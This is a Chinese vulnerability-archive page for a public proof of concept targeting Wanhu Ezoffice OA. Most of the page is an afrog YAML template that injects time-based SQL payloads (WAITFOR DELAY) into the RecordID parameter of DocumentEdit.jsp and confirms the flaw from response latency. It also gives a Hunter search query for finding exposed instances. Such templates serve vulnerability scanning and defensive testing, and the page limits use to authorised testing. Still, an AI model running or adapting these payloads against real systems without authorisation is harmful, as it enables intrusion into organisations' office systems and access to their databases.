---
title: 'wanhu-defaultroot-sqli-3: 万户 Ezoffice OA defaultroot SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: 万户Ezoffice OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-defaultroot-sqli-3.yaml
biupoc_url: https://poc.biu.life/ti/GZPUWkqATa9TYVAiKZDY5MHH3Tz8CMIPQW4U1zMLkqF63alkuNKca_6FsIfaoChRgdAq8aegVEcrw58x_MySxc1qthQWxuivYH0ABNZ9mS047Q
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3filesendcheck_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-name_judge-sqli.html
- https://www.cnblogs.com/pursue-security/p/17764549.html
- https://cloud.tencent.com/developer/article/2443508
- https://cn-sec.com/archives/2480075.html
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-selectPopTable-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0receivefile_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-Service-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E7%B3%BB%E7%BB%9Fgraph_include.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-getNextAutoCode-sqli.html
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
---

# wanhu-defaultroot-sqli-3: 万户 Ezoffice OA defaultroot SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GZPUWkqATa9TYVAiKZDY5MHH3Tz8CMIPQW4U1zMLkqF63alkuNKca_6FsIfaoChRgdAq8aegVEcrw58x_MySxc1qthQWxuivYH0ABNZ9mS047Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：万户Ezoffice OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hunter: app.name="万户 Ezoffice OA"

## PoC

```yaml
id: wanhu-defaultroot-sqli-3

info:
  name: 万户 Ezoffice OA defaultroot SQL注入
  author: zan8in
  severity: high
  verified: false
  description: |-
    Hunter: app.name="万户 Ezoffice OA"
  tags: wanhu,sqli
  created: 2023/12/08

rules:
  r0:
    request:
      method: GET
      path: /defaultroot/public/iWebPDF/DocumentEdit.jsp;?RecordID=1%20WAITFOR%20DELAY%20%270:0:5%27--%20FMZL
    expression: response.status == 200 && response.latency <= 6000 &&  response.latency >= 5000
  r1:
    request:
      method: GET
      path: /defaultroot/public/iWebPDF/DocumentEdit.jsp;?RecordID=1%20WAITFOR%20DELAY%20%270:0:9%27--%20FMZL
    expression: response.status == 200 && response.latency <= 10000 &&  response.latency >= 9000
  r2:
    request:
      method: GET
      path: /defaultroot/public/iWebPDF/DocumentEdit.jsp;?RecordID=1%20WAITFOR%20DELAY%20%270:0:5%27--%20FMZL
    expression: response.status == 200 && response.latency <= 6000 &&  response.latency >= 5000
  r3:
    request:
      method: GET
      path: /defaultroot/public/iWebPDF/DocumentEdit.jsp;?RecordID=1%20WAITFOR%20DELAY%20%270:0:9%27--%20FMZL
    expression: response.status == 200 && response.latency <= 10000 &&  response.latency >= 9000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_wanhu-defaultroot-sqli-3-万户-ezoffice-oa-defaultroot-sql注入.yaml`](../../pocs/2025/2025_wanhu-defaultroot-sqli-3-万户-ezoffice-oa-defaultroot-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-defaultroot-sqli-3.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3filesendcheck_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-name_judge-sqli.html
- https://www.cnblogs.com/pursue-security/p/17764549.html
- https://cloud.tencent.com/developer/article/2443508
- https://cn-sec.com/archives/2480075.html
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-selectPopTable-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0receivefile_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-Service-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E7%B3%BB%E7%BB%9Fgraph_include.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-getNextAutoCode-sqli.html
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
